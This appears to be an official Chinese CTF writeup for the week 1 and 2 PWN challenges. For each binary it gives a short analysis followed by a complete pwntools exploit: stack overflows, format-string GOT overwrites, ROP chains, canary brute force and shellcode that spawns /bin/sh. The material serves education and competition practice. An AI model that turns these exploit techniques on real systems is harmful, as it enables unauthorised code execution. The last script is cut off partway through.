# PWN

[返回官方 Writeup 目录](README.md) · [返回仓库首页](../../README.md)


<a id="week-1"></a>

## w1

<a id="challenge-11"></a>

### Sign In

没什么好说的，就纯文字游戏，计算题反转大小写互换和凯撒，只要用pwntools写一个脚本完成交互就行



#### exp

```Python
from pwn import *
import re

context.log_level = 'debug'

HOST = 'nc1.ctfplus.cn'
PORT = 46456

io = remote(HOST,PORT)

def parse_answer(line):
    """Given one prompt line, return the answer string."""
    if 'Calculate' in line:
        a, op, b = re.search(r'Calculate (-?\d+) ([+*-]) (-?\d+): ', line).groups()
        return str({'*': int(a) * int(b), '+': int(a) + int(b), '-': int(a) - int(b)}[op])
    if 'Reverse' in line:
        s = re.search(r"'([A-Za-z]+)': ", line).group(1)
        return s[::-1]
    if 'Swap' in line:
        s = re.search(r"'([A-Za-z]+)': ", line).group(1)
        return s.swapcase()
    if 'Caesar' in line:
        n, s = re.search(r"Caesar shift (\d+) on '([A-Za-z]+)': ", line).groups()
        n = int(n)
        return ''.join(
            chr((ord(c) - ord('a' if c.islower() else 'A') + n) % 26
                + ord('a' if c.islower() else 'A'))
            for c in s
        )
    raise SystemExit('UNPARSED: ' + line)

def round(count):
    for _ in range(count):
        line = io.recvuntil(b': ').decode()
        io.sendline(parse_answer(line).encode())
    io.recvuntil(b'passed')

io.recvuntil(b'[Round 1]'); io.recvuntil(b'\n')
round(10)

io.recvuntil(b'[Round 2]'); io.recvuntil(b'\n')
round(10)

io.recvuntil(b'[Round 3]'); io.recvuntil(b'\n')
round(20)

io.interactive()
```



<a id="challenge-14"></a>

### Ennead

保护

```YAML
Arch:     amd64-64-little
RELRO:    Partial RELRO
Stack:    No canary found
NX:       NX enabled
PIE:      No PIE (0x400000)
```

switch的case里有一个隐藏的9

![image\.png](assets/image%2012.png)

继续进入emergency\_unlock0\(\)

![image\-1\.png](assets/image-1.png)

这里有一个gets，可以溢出

![image\-2\.png](assets/image-2.png)

直接ret到后门即可

![image\-3\.png](assets/image-3.png)

#### Exp

```Python
#!/usr/bin/python3
from pwn import *

context(arch = 'amd64',os = 'linux',log_level = 'debug')
ELF_PATH = './chall'

# io = process(ELF_PATH)
io = remote('nc1.ctfplus.cn',16437)

def menu(choice):
    io.recvuntil(b'> ')
    io.sendline(str(choice).encode())

# ---- 1) enter the hidden maintenance channel ----
menu(9)

# ---- 2) bypass the password check with an empty input ----
io.recvuntil(b'[MAINT] password> ')
io.sendline(b'')

# ---- 3) overwrite the return address with backdoor() ----
io.recvuntil(b'[MAINT] code> ')
payload = cyclic(0x48) + p64(0x40186E)
io.sendline(payload)

io.interactive()
```

<a id="challenge-15"></a>

### **Fortune**

检查保护

```YAML
Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```



在tell\_fortune\(\)中存在格式化字符串漏洞

![image\-4\.png](assets/image-4.png)

set\_name\(\)中可以修改全局变量name的值

![image\-5\.png](assets/image-5.png)

greet\(\)中调用了puts\(name\)

![image\-6\.png](assets/image-6.png)



因此只需要利用格式化字符串漏洞劫持puts的got表项到system，同时修改name的值为/bin/sh，即可在greet中执行system\('"bin/sh"\)

#### Exp

```Python
#!/usr/bin/python3
from pwn import *

context(arch = 'amd64',os = 'linux',log_level = 'debug')
ELF_PATH = './chall'
LIBC_PATH = './libc.so.6'

io = process(ELF_PATH)
elf = ELF(ELF_PATH)
libc = ELF(LIBC_PATH)

def menu(choice):
    io.recvuntil(b'> ')
    io.sendline(str(choice).encode())

menu(3)
io.recvuntil(b'[FORTUNE] speak your wish> ')
payload = b'%9$saaaa' + p64(elf.got['puts'])
io.sendline(payload)
io.recvuntil(b'[FORTUNE] your fortune: ')
libc.address = u64(io.recvuntil('aaaa',drop = True).ljust(8,b'\x00'))  - libc.sym['puts']
log.success(hex(libc.address))

menu(1)
io.recvuntil(b'[FORTUNE] tell me your name> ')
io.sendline(b'/bin/sh')

log.info(hex(libc.sym['system']))
log.info(hex(libc.sym['puts']))

part1 = libc.sym['system'] & 0xff0000
part1 = part1 >> 16
part2 = libc.sym['system'] & 0xffff

menu(3)
io.recvuntil(b'[FORTUNE] speak your wish> ')
payload = f'%{part1}c%12$hhn%{part2-part1}c%13$hn'.encode()
payload += b'a' * (32 - len(payload))
payload += p64(elf.got['puts']+2) + p64(elf.got['puts'])
io.sendline(payload)

menu(2)

io.interactive()
```

<a id="challenge-16"></a>

### BadElevator

检查保护

```YAML
Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

可以修复一下结构体，本身结构也不复杂可以直接猜测

```C
typedef struct {
    int current_floor;
    int door_open;
    int passengers;
    int target_floor;
    int state;
    int fault_code;
} Elevator;
```

main依旧是一个调度菜单

![image\-7\.png](assets/image-7.png)

命令名经 XOR 0x2A 编码（如 "IKFF" 解密为 "call"），逆向还原命令表后，先 call 越界楼层（如 100）触发 FAULT，再输入 maint 进入维护模式

![image\-8\.png](assets/image-8.png)

show\_log\(\)中无 Canary，write 固定 0x38 字节把 buf\[0x20\] 之后的 saved rbp 与返回地址写出，用于取得 PIE 基址

![image\-9\.png](assets/image-9.png)

rebuild\_map\(\)中有alloca\(\)可以用于调整栈，alloca结束后写入点越过 Canary（rbp\-8）直接落在返回地址（rbp\+8），实现绕过 canary

![image\-10\.png](assets/image-10.png)

#### Exp

```Python
#!/usr/bin/python3
from pwn import *

context(arch = 'amd64',os = 'linux',log_level = 'debug')
ELF_PATH = './chall'
LIBC_PATH = './libc.so.6'

io = process(ELF_PATH)
# io = remote('nc1.ctfplus.cn',41004)
elf = ELF(ELF_PATH)
libc = ELF(LIBC_PATH)

def cmd(s):
    io.sendlineafter(b'> ', s)

def rebuild(count, off, payload):
    cmd(b'rebuild')
    io.sendlineafter(b'floor count> ', str(count).encode())
    io.sendlineafter(b'write offset> ', str(off).encode())
    io.sendlineafter(b'write length> ', str(len(payload)).encode())
    io.sendafter(b'map data> ', payload)

cmd(b'call')
io.sendlineafter(b'floor> ', b'100') # 使电梯故障
cmd(b'maint')
cmd(b'log') # 泄露pie base
io.sendlineafter(b'log index> ',b'a'*0x20)
io.recvuntil(b'a'*0x20)
saved_rbp = u64(io.recv(8))
elf.address = u64(io.recv(8)) - 0x19d4
log.info('pie_base: ' + hex(elf.address))

pop_rdi = elf.address + 0x12dd
ret_addr = elf.address + 0x12de
enter_maint = elf.address + 0x1945
show_log_ret = elf.address + 0x19d4

payload1 = p64(pop_rdi) + p64(elf.got['puts']) + p64(elf.plt['puts']) + p64(enter_maint)
rebuild(1,0x68,payload1)
libc.address = u64(io.recvuntil(b'\n', drop = True).ljust(8, b'\x00')) - libc.sym['puts']
log.info('libc_base: ' + hex(libc.address))

rop2 = p64(pop_rdi) + p64(next(libc.search(b'/bin/sh'))) + p64(ret_addr) + p64(libc.sym['system'])
rebuild(1, 0x68, rop2)

io.interactive()
```

<a id="challenge-17"></a>

### Offshore

检查保护

```Python
Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        PIE enabled
```

这个题目实际上使用的libc库是完全重写的，库函数名字也啥都带点，所以逆向起来比较烧心

虽然程序本体里没有沙箱，但是实际上在最开始调用的pthread\_cancel\_unwind\(\)里限制了仅限orw

![image\-13\.png](assets/image-13.png)

各种需要的地址在 case 3 里都给出了

case 4中调用了read\_manifest\_line\(\)两次，大小分别是0x38和0x200

![image\-11\.png](assets/image-11.png)

![image\-12\.png](assets/image-12.png)

显然，输入0x200时大小远大于 v5，可以溢出



libc里有 system\(\) 但是是假的，但是各种gadget都齐全

```YAML
❯ ROPgadget --binary ./libc.so.6 --only "pop|ret"
Gadgets information
============================================================
0x000000000000116d : pop r15 ; ret
0x0000000000001174 : pop rax ; ret
0x00000000000010ce : pop rbx ; ret
0x0000000000001169 : pop rdi ; ret
0x0000000000001171 : pop rdx ; ret
0x000000000000116c : pop rsi ; pop r15 ; ret
0x0000000000001030 : ret

Unique gadgets found: 7

❯ ROPgadget --binary ./libc.so.6 --only "syscall"
Gadgets information
============================================================
0x000000000000102e : syscall

Unique gadgets found: 1
```

直接溢出然后写orw即可

#### Exp

```Python
from pwn import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')
ELF_PATH = './chall'
LIBC_PATH = './libc.so.6'

FLAG_PATH = './flag'

io = process(ELF_PATH)
# io = remote('nc1.ctfplus.cn', 41004)
elf = ELF(ELF_PATH)
libc = ELF(LIBC_PATH)

def cmd(s):
    io.sendlineafter(b'berth > ', s)

def manifest(payload):
    cmd(b'4')
    io.sendlineafter(b'records to load : ', b'1')
    io.sendafter(b'header line : ', b'\t' + b'H' * 0x37)
    io.sendafter(b'cargo line : ', payload + FLAG_PATH.encode().ljust(0x40, b'\x00'))

cmd(b'3')
io.recvuntil(b'0x')
libc.address = int(io.recvuntil(b'-', drop = True), 16)
log.info('libc_base: ' + hex(libc.address))

pop_rdi = libc.sym['crypto_aes_round']
pop_rsi = libc.sym['crypto_chacha_block']
pop_rdx = libc.sym['crypto_poly1305_update']
read_addr = libc.sym['vulkan_ring_push']
write_addr = libc.sym['__gnu_lto_hash']
open_addr = libc.sym['ns_resolve_ptr']
exit_addr = libc.sym['xz_decoder_reset']
scratch = libc.sym['jemalloc_arena_ctl']
outbuf = scratch + 0x100

rop = p64(pop_rdi) + p64(0) + p64(pop_rsi) + p64(scratch) + p64(0) + p64(pop_rdx) + p64(0x40) + p64(read_addr)
rop += p64(pop_rdi) + p64(scratch) + p64(pop_rsi) + p64(0) + p64(0) + p64(pop_rdx) + p64(0) + p64(open_addr)
rop += p64(pop_rdi) + p64(3) + p64(pop_rsi) + p64(outbuf) + p64(0) + p64(pop_rdx) + p64(0x100) + p64(read_addr)
rop += p64(pop_rdi) + p64(1) + p64(pop_rsi) + p64(outbuf) + p64(0) + p64(pop_rdx) + p64(0x100) + p64(write_addr)
rop += p64(pop_rdi) + p64(0) + p64(exit_addr)

payload = b'\t' + b'A' * 0x57 + rop
payload = payload.ljust(0x200, b'A')

manifest(payload)

io.interactive()
```









<a id="week-2"></a>

## w2

<a id="challenge-44"></a>

### 愛の代価

#### 分析

16×16 地牢。影子 canary 在 `overflow_frame` 里：输入长度最多 1314，超过 512 就覆盖 `expect = canary ^ 0x90`。吻合则打印提示并 **正常返回**，于是可以溢出返回地址。

一般步骤：

1. 捡福音魔法书和火石（或水石）。

2. 背包里书\+魔导石学会魔法，读 15 次书解锁 `code`。影子 canary 预填在 512 字节缓冲后面，每次只改多一个字节；对不上就还在背包里，对上了书也不毁，同一轮继续写。真 canary = shadow ^ 0x90。

3. 物品坐标编码了 `main` 的字节，还原 PIE。

4. 再进 `overflow_frame`：溢出 `pop rdi; puts(got.puts); overflow_frame` 泄 libc。

5. 第二次：`ret; pop rdi; /bin/sh; system`。

`pop_rdi_gadget` / `ret_gadget` 在 `.text`。`book_reads` 死后不重置影子canary；`finall4` 起影子对不上也不再强制自杀

#### Exp

```Python
#!/usr/bin/env python3
from pwn import *
import socket
import sys
import time

exe = ELF("./chall")
context.binary = exe
context.timeout = 30

if args.REMOTE:
    HOST, PORT = sys.argv[1], int(sys.argv[2])
    r = remote(HOST, PORT, timeout=30)
    r.sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
else:
    r = process([exe.path])

BOARD_SIZE = 16
BUF = 512
BOOK = "福音魔法书"
FIRE = "多瑙的红素萤石"
WATER = "凛月的水晶"
AVOID = "避死之书"
EARTH = "清透明月的顽石"
GRASS = "碧波翡翠"
DIARY = "被撕去多页的日记"
POTION = "强效药水"
ITEMS = [BOOK, FIRE, WATER, EARTH, GRASS, AVOID, DIARY, POTION]
NEED = (BOOK, FIRE)
PLACE_ORDER = [0, 6, 5, 4, 3, 2, 1, 7]

B_FOUND = "发现这里有 ".encode()
B_FEET = "脚边躺着 ".encode()
B_PICK = "你捡起了 ".encode()
B_BAG = "放进背包".encode()
B_NORTH = "走向北".encode()
B_SOUTH = "走向南".encode()
B_WEST = "走向西".encode()
B_EAST = "走向东".encode()
B_WALL = "撞上了冰冷的石墙".encode()
B_LIVE = "活下去".encode()
B_WIN = "影子 canary 吻合".encode()
B_CLOSE = "合上了背包".encode()
B_LEN = "读取长度：".encode()
NAME_B = [n.encode() for n in ITEMS]

player_x = 0
player_y = 0
item_pos = {}
held = set()

def send_cmd(cmd):
    global player_x, player_y, held
    r.sendline(cmd.encode() if isinstance(cmd, str) else cmd)
    raw = r.recvuntil(b"> ")

    if raw.count(B_LIVE) >= 20:
        player_x = 0
        player_y = 0
        held = set()
        return raw

    if B_WALL not in raw:
        if cmd in ("w", "W") and B_NORTH in raw:
            player_y -= 1
        elif cmd in ("s", "S") and B_SOUTH in raw:
            player_y += 1
        elif cmd in ("a", "A") and B_WEST in raw:
            player_x -= 1
        elif cmd in ("d", "D") and B_EAST in raw:
            player_x += 1
        if B_BAG in raw:
            for name, nb in zip(ITEMS, NAME_B):
                if B_PICK + nb in raw:
                    held.add(name)

    for name, nb in zip(ITEMS, NAME_B):
        if name in item_pos:
            continue
        if B_FOUND + nb in raw or B_FEET + nb in raw:
            item_pos[name] = (player_x, player_y)
            log.info(f"found {name} at {item_pos[name]}")
    return raw

def grab_standing():
    for name in NEED:
        if item_pos.get(name) == (player_x, player_y) and name not in held:
            send_cmd("grab")

def byte_index(item):
    if item == 0:
        return 7
    if item == 7:
        return 0
    return item

def place(known):
    board = [[0] * 16 for _ in range(16)]
    out = {}
    for item in PLACE_ORDER:
        if item not in known:
            continue
        value = known[item]
        cx = (value >> 4) & 0xF
        cy = value & 0xF
        while board[cy][cx]:
            cx = (cx + 1) % 16
            if cx == 0:
                cy = (cy + 1) % 16
        board[cy][cx] = item + 1
        out[item] = (cx, cy)
    return out

def recover_main():
    main_off = exe.sym.main
    low12 = main_off & 0xFFF
    states = [{}]
    positions = {ITEMS.index(name): spot for name, spot in item_pos.items()}
    for item in PLACE_ORDER:
        target = positions[item]
        nxt = []
        for known in states:
            for value in range(256):
                if byte_index(item) == 0 and value != (low12 & 0xFF):
                    continue
                if byte_index(item) == 1 and (value & 0xF) != ((low12 >> 8) & 0xF):
                    continue
                test = dict(known)
                test[item] = value
                if place(test).get(item) == target:
                    nxt.append(test)
        states = nxt
    addrs = []
    for known in states:
        addr_bytes = [0] * 8
        for item, value in known.items():
            addr_bytes[byte_index(item)] = value
        addr = u64(bytes(addr_bytes))
        if (addr - main_off) & 0xFFF == 0 and addr < 0x800000000000:
            addrs.append(addr)
    addrs = list(dict.fromkeys(addrs))
    if len(addrs) == 1:
        return addrs[0]
    if r.poll() is None:
        try:
            with open(f"/proc/{r.pid}/maps") as mf:
                for line in mf:
                    parts = line.split()
                    if len(parts) >= 6 and parts[2] == "00000000" and (
                        "isekai" in parts[-1] or parts[-1].endswith("/chall")
                    ):
                        base = int(parts[0].split("-")[0], 16)
                        return base + main_off
        except Exception:
            pass
    aligned = [a for a in addrs if ((a - main_off) & 0x1FFFFF) == 0]
    if len(aligned) == 1:
        return aligned[0]
    log.error(f"main address is ambiguous: {[hex(a) for a in addrs]}")
    return addrs[0]

def walk_bytes(x, y, tx, ty):
    buf = b""
    while x < tx:
        buf += b"d\n"
        x += 1
    while x > tx:
        buf += b"a\n"
        x -= 1
    while y < ty:
        buf += b"s\n"
        y += 1
    while y > ty:
        buf += b"w\n"
        y -= 1
    return buf, x, y

def die():
    global player_x, player_y, held
    r.send(b"fire\n" * 10)
    buf = b""
    while buf.count(B_LIVE) < 20:
        buf += r.recv(4096)
    r.recvuntil(b"> ")
    player_x = 0
    player_y = 0
    held = set()

def prepare_code():
    global code_unlocked, player_x, player_y, held
    part, x, y = walk_bytes(player_x, player_y, *item_pos[BOOK])
    buf = part + b"grab\n"
    part, x, y = walk_bytes(x, y, *item_pos[FIRE])
    buf += part + b"grab\nbag\n"
    player_x, player_y = x, y
    held.add(BOOK)
    held.add(FIRE)
    if not code_unlocked:
        r.send(buf)
        r.recvuntil(b"bag> ")
        r.send(b"2 1 2\n")
        r.recvuntil(b"bag> ")
        for i in range(15):
            r.sendline(b"1 1")
            r.recvuntil(b"bag> ")
            if i == 0 or i == 14:
                log.info(f"book {i+1}/15")
        code_unlocked = True
        r.sendline(b"4")
        r.recvuntil(B_LEN)
        return
    r.send(buf + b"2 1 2\n4\n")
    r.recvuntil(B_LEN)

r.recvuntil(b"> ")
send_cmd("look")
grab_standing()
while len(item_pos) < 8 or any(name not in held for name in NEED):
    if player_y % 2 == 0 and player_x < BOARD_SIZE - 1:
        send_cmd("d")
    elif player_y % 2 == 1 and player_x > 0:
        send_cmd("a")
    elif player_y < BOARD_SIZE - 1:
        send_cmd("s")
    else:
        log.error("map ended before the needed items")
    grab_standing()

log.info(f"book {item_pos[BOOK]} fire {item_pos[FIRE]}")

shadow = bytearray([0x90])
code_unlocked = False
t0 = time.time()
in_bag = False

for index in range(1, 8):
    for guess in range(256):
        if guess % 32 == 0:
            log.info(f"brute byte {index}/7 guess {guess} t={time.time()-t0:.0f}s")
        if not in_bag:
            prepare_code()
            in_bag = True
        else:
            r.sendline(b"4")
            r.recvuntil(B_LEN)
        payload = b"A" * BUF + bytes(shadow) + bytes([guess])
        r.send(str(len(payload)).encode() + b"\n" + payload)
        raw = r.recvuntil([B_WIN, B_CLOSE, b"bag> ", b"> "])

        if B_WIN in raw:
            shadow.append(guess)
            log.success(f"byte {index} = {guess:#04x} t={time.time()-t0:.0f}s")
            if b"bag> " not in raw:
                r.recvuntil(b"bag> ")
            in_bag = True
            break

        if B_CLOSE in raw:
            die()
            in_bag = False
            continue

        if raw.endswith(b"bag> "):
            continue

        log.error(f"unexpected reply: {raw[-120:]}")
        die()
        in_bag = False
    else:
        log.error(f"byte {index} not found")

shadow_val = u64(bytes(shadow))
real_canary = shadow_val ^ 0x90
log.success(f"shadow = {shadow.hex()}")
log.success(f"canary = {hex(real_canary)}")

main_addr = recover_main()
exe.address = main_addr - exe.sym.main
libc = ELF("./libc.so.6", checksec=False)
log.success(f"main = {hex(main_addr)}")
log.success(f"pie  = {hex(exe.address)}")

if not in_bag:
    prepare_code()
else:
    r.sendline(b"4")
    r.recvuntil(B_LEN)

pop_rdi = exe.sym.pop_rdi_gadget
ret = exe.sym.ret_gadget
leak = flat(
    b"A" * BUF,
    p64(shadow_val),
    p64(real_canary),
    p64(0),
    p64(pop_rdi),
    p64(exe.got.puts),
    p64(exe.plt.puts),
    p64(exe.sym.overflow_frame),
)
r.send(str(len(leak)).encode() + b"\n" + leak)
leaked = r.recvuntil(B_LEN)
mark = "影子 canary 吻合。\n".encode()
raw = leaked[leaked.find(mark) + len(mark) :].split(b"\n", 1)[0]
puts_addr = u64(raw.ljust(8, b"\x00"))
libc.address = puts_addr - libc.sym.puts
log.success(f"puts = {hex(puts_addr)}")
log.success(f"libc = {hex(libc.address)}")

stage2 = flat(
    b"A" * BUF,
    p64(shadow_val),
    p64(real_canary),
    p64(0),
    p64(ret),
    p64(pop_rdi),
    p64(next(libc.search(b"/bin/sh\x00"))),
    p64(libc.sym.system),
)
r.send(str(len(stage2)).encode() + b"\n" + stage2)
sleep(0.4)
r.sendline(b"cat flag")
r.sendline(b"cat flag.txt")
r.sendline(b"id")
print(r.recvrepeat(timeout=5))
r.close()

```

<a id="challenge-42"></a>

### 虚拟终点

32 位、无 PIE。菜单：选 Destination、写 wish、进空间。`go_space` 按页 `mprotect` \+ `read(0, page, 0x1000)`，`eax` 里残留 `[ebp-0x300]`，最后 `call [ecx+0x800]`

Destination 填 `9`，mmap 固定在 `0x90000000`。循环写 0x800 页，每页末尾放 `xchg` gadget，把控制流劫持到 RWX 页上的 shellcode

关键 gadget：

- `xchg` `0x80492E7`

- `sub_ret` `0x80492ec`

- `push_ret` `0x080493BB`

- `mp_jm` `0x080492FD`

最后选 `3` 进空间，执行 shellcode

#### Exp

```Python

from pwn import *
context(os='linux', arch='i386', log_level='debug', terminal=['tmux', 'sp', '-h'])
io = process("./pwn")
def read(pay):
    io.sendlineafter(b"your chioce:\n",b'1')
    io.sendafter(b'Leave Your wish \n',pay)
io.sendlineafter((b"wich Destination do you want to go\n"),str(9).encode())
shllcode = asm(shellcraft.i386.linux.sh())
for i in range(0x500): 
    pay = (p32(0x80493BB)+p32(0x80492ec)).ljust(0x70,b'\x00')
    pay = ((pay+p32(0x90909000)+b'a'*(0xc-4)+p32(0x1000)+p32(0x080492FD )*4+p8(0x90)*40+shllcode).ljust(0x800,p8(0x90))+p32(0x80492E7)).ljust(0x1000,p8(0x90))
    read(pay)  
io.sendlineafter(b"your chioce:\n",b'2')
io.sendafter(b"you find the Virtual Destination\n",p32(0x90909090)*960)
io.sendlineafter(b"your chioce:\n",b'3')
io.interactive()s
```

<a id="challenge-41"></a>

### Alpha\#

井字棋，电脑用 minimax 完美下。赢了 得 flag，

`playerMove` 下标 `(x-1)*3+(y-1)`，非法判定是：

if \(index \>= 0 \&\& index \< 9 \&\& board\[index\] \!= ' '\)
     invalid;
 else
     board\[index\] = player;

越界写是允许的。BSS：`player` `0x4050`，`computer` `0x4051`，`board` `0x4068`。

`-7, 2` → index `-24`，写到 `player`。再下 `3, 3` 得到 X 对角，`checkWin` 判玩家赢



#### exp

```Python
#!/usr/bin/env python3
from pwn import *
import sys

context.log_level = "info"
if args.REMOTE:
    r = remote(sys.argv[1], int(sys.argv[2]), timeout=8)
else:
    r = process("./chall")
r.recvuntil(b"Enter row")
r.sendline(b"-7")
r.recvuntil(b"column")
r.sendline(b"2")
r.recvuntil(b"Enter row")
r.sendline(b"3")
r.recvuntil(b"column")
r.sendline(b"3")
out = r.recvrepeat(timeout=4)
r.close()
print(out.decode(errors="replace"))
if b"SYC{" not in out:
    raise SystemExit("fail")

```



<a id="challenge-45"></a>

### Mission Seek

栈帧递归格式化字符串，相对简单。

```Python
from pwn import *
*#-----------------------------------------------------------------------------------------*
*### Part of Context ###*
*#-----------------------------------------------------------------------------------------*
ifdebug = 0
ifproxy = 0
proxy_host = ''
proxy_port = 0
proxy_user = ''
proxy_pass = ''
Arch = 'amd64'
Log = 'debug' if ifdebug else 'info'
if ifproxy == 1:
    context.proxy(socks.SOCKS5, proxy_host, proxy_port, True, proxy_user, proxy_pass)
context(os = 'linux', arch = Arch, log_level = Log)
context.terminal = ['tmux', 'sp', '-h']
*#-----------------------------------------------------------------------------------------*
*### Part of IO ###*
*#-----------------------------------------------------------------------------------------*
*# 在 src/ 目录下运行；远程把 IOchoice 改成 3 并填 target_ip / target_port*
file_name = './pwn'
libc_name = './libc.so.6'
*#IO*
IOchoice = 3 *# 0 => process, 3 => remote*
target_ip = 'nc1.ctfplus.cn'
target_port = 23785
if IOchoice == 0: *# 0 => process*
    *# 直接用题目自带的 ld/libc 启动，避免本机 glibc 版本与远程不一致（等价于 patchelf）*
    io = process(['./ld-linux-x86-64.so.2', '--library-path', '.', file_name])
    log.success("Succeed to run the program!")
elif IOchoice == 3: *# 3 => remote*
    io = remote(target_ip, target_port)
    log.success("Succeed to connect the server!")
    log.info("Good Luck :)")
else :
    log.error("Invalid choice!")
if file_name != '':
    elf = ELF(file_name, checksec=False)
if libc_name != '':
    libc = ELF(libc_name, checksec=False)
*#-----------------------------------------------------------------------------------------*
*### Part of rename ###*
*#-----------------------------------------------------------------------------------------*
rv = lambda x            : io.recv(x)
rl = lambda a=False      : io.recvline(a)
ru = lambda a,b=True     : io.recvuntil(a,b)
rn = lambda x            : io.recvn(x)
sd = lambda x            : io.send(x)
sl = lambda x            : io.sendline(x)
sa = lambda a,b          : io.sendafter(a,b)
sla = lambda a,b         : io.sendlineafter(a,b)
uu32 = lambda             : u32(io.recv(4).ljust(4,b'\x00'))
uu64 = lambda             : u64(io.recv(6).ljust(8,b'\x00'))
ucny64 = lambda           : u64(io.recv(8).rjust(8,b'\x00'))
inter = lambda           : io.interactive()
lg = lambda s,addr       : log.info('\033[1;31;40m %s --> 0x%x \033[0m' % (s,addr))
pad = lambda a,b           : print("\x1B[1;36m[+]{} =====> 0x%x \x1B[0m".format(a)%b)
cha = lambda x              : str(x).encode()
*#-----------------------------------------------------------------------------------------*
*### Part of exploit ###*
*#-----------------------------------------------------------------------------------------*
*# explore() 每层在栈上留一个 Record（mark, parent, inscription, depth, magic, scratch），*
*# 并且 enter/leave 都会 printf(inscription) 一次。位置参数里：*
*#   %16$hn  -> 往 rec.mark 当前指向的地址写 2 字节*
*#   %7$hn   -> 往 &rec 写，也就是改 rec.mark 本身（影响下一次 printf）*
*#   %10$hn  -> 往 echo 函数保存的 saved rbp 写，也就是改本层 explore() 的 saved rbp*
*# glibc 在 printf 开始前就预取好所有位置参数，所以“enter 改 mark，leave 再写”是两拍，正好够用。*
FRAME     = 0x80      *# 每层 explore() 的栈帧间隔*
MARK_SLOT = 16        *# rec.mark（指向本层 scratch）的位置参数下标*
REC_SLOT  = 7         *# &rec 的位置参数下标（echo 函数保存的 rdi）*
RBP_SLOT  = 10        *# echo 函数保存的 saved rbp == 本层 explore() 的 rbp*
LIBC_RET  = 0x2a1ca   *# 第 0 层 %31$p 泄漏的是 main 的返回地址（libc 内偏移）*
ONE_GADGET= 0xef52b   *# execve("/bin/sh", rbp-0x50, [rbp-0x78])，要求 rax == 0 且 [rbp-0x78] == 0*

def fmt(*writes):
    *# 生成只含位置参数的格式串：按写入值升序排，%hn 写入的就是已输出的字符数*
    out, cur = b'', 0
    for slot, val in sorted(writes, key=lambda w: w[1]):
        if val > cur:
            out += b'%%1$%dc' % (val - cur)
            cur = val
        out += b'%%%d$hn' % slot
    return out

*# 第 0 层：泄漏本层 mark（栈地址）与 main 的返回地址（libc）*
*# 铭文和“深入”的选择可以一起发：read_choice 只吃到本行换行，不会污染下一层*
sd(b'%16$p|%31$p\nd\n')
ru(b'--- stratum 0 ---\n')
leak = ru(b'\n<<SEEK::ENTER::END>>')  *# 模板里的 ru 默认 drop=True，返回值不含分隔符*
mark0, libc_ret = [int(x, 16) for x in leak.split(b'|')]
R0        = mark0 + 0x28
libc_base = libc_ret - LIBC_RET
gadget    = libc_base + ONE_GADGET
lg('stack', R0)
lg('libc_base', libc_base)
lg('one_gadget', gadget)

*# 选 victim 层 d：保证第 d/d+1/d+2 层改写后的 mark 与目标地址在同一个 64K 页内*
*# （%hn 只能改低 2 字节）。d=1 只有约 0.6% 的情况不满足，这时自动往深一层退。*
d = next(d for d in range(1, 11)
         if 0x128 <= ((R0 - FRAME*d) & 0xffff) <= 0xff7f)
Rd      = R0 - FRAME*d
Vd      = Rd + 8          *# victim 层 explore() 的返回地址*
rbp_new = Rd + 0x58       *# 使 [rbp_new-0x78] 指向本层 scratch 里恒为 0 的空闲 8 字节*
log.info('victim depth = %d, ret = %#x', d, Vd)

*# 第 d 层：mark -> Vd，改 saved rbp，离开时写 gadget 的最低 2 字节*
f0 = fmt((REC_SLOT, Vd & 0xffff),
         (RBP_SLOT, rbp_new & 0xffff),
         (MARK_SLOT, gadget & 0xffff))
*# 第 d+1 / d+2 层：mark -> Vd+2 / Vd+4，离开时分别写中间 2 字节和高 2 字节*
f1 = fmt((REC_SLOT, (Vd + 2) & 0xffff),
         (MARK_SLOT, (gadget >> 16) & 0xffff))
f2 = fmt((REC_SLOT, (Vd + 4) & 0xffff),
         (MARK_SLOT, (gadget >> 32) & 0xffff))

*# 下潜到第 d+2 层，再逐层返回；返回第 d 层时 ret 落到 one_gadget*
*# 选择跟着铭文一起发，只按 ENTER/LEAVE 标记同步，避免填充字符里出现 “> ” 造成误判*
for _ in range(d - 1):
    sd(b'A\nd\n')
    ru(b'<<SEEK::ENTER::END>>')
for i, f in enumerate((f0, f1, f2)):
    sd(f + b'\n' + (b'r\n' if i == 2 else b'd\n'))
    ru(b'<<SEEK::ENTER::END>>')
for _ in range(3):
    ru(b'<<SEEK::LEAVE::END>>')

log.success('got shell!')
*# sl(b'cat flag')*
inter()

```



<a id="challenge-43"></a>

### Mission Nothingness

全0shellcode拓展写，考点在cx作为read syscall时会暂存ip，也就是当寄存器全为0时syscall，cx会被赋值。

```Python
from pwn import *
*#-----------------------------------------------------------------------------------------*
*### Part of Context ###*
*#-----------------------------------------------------------------------------------------*
archChoice = 1*#0*
ifdebug = 1*#0*
ifproxy = 0*#1*
proxy_host = ''
proxy_port = 0
proxy_user = ''
proxy_pass = ''
if archChoice == 1:
    Arch = 'amd64'
elif archChoice == 0:
    Arch = 'i386'
elif archChoice == 2:
    Arch = 'mipsel'
else :
    log.error("Invalid num!")
if ifdebug == 1:
    Log = 'debug'
elif ifdebug == 0:
    Log = 'info'
else :
    log.error("Invalid num!")
if ifproxy == 1:
    context.proxy(socks.SOCKS5, proxy_host, proxy_port, True, proxy_user, proxy_pass)
context(os = 'linux', arch = Arch, log_level = Log)
context.terminal = ['tmux', 'sp', '-h']
*#-----------------------------------------------------------------------------------------*
*### Part of IO ###*
*#-----------------------------------------------------------------------------------------*
file_name = './pwn'
libc_name = ''
b_string = ''
b_slice = []
ifpie = 0
*#breakpoint solved*
for i in b_slice:
    if type(i) == int and ifpie:
        b_string += f"bbase({i})\n"
    elif type(i) == int :
        b_string += f"b *{hex(i)}\n"
    else :
        if type(i) == str:
            b_string += f"b *" + i + f"\n"
*#IO*
IOchoice = 3
target_ip = 'nc1.ctfplus.cn'
target_port = 37101
if IOchoice == 0: *# 0 => process*
    io = process(file_name)
    log.success("Succeed to run the program!")

elif IOchoice == 1: *# 1 => attach*
    io = process(file_name)
    gdb.attach(io, b_string)
    log.success("Succeed to attach debugger to the program!")
    log.info(f"Break_points have been set:\n" + b_string)

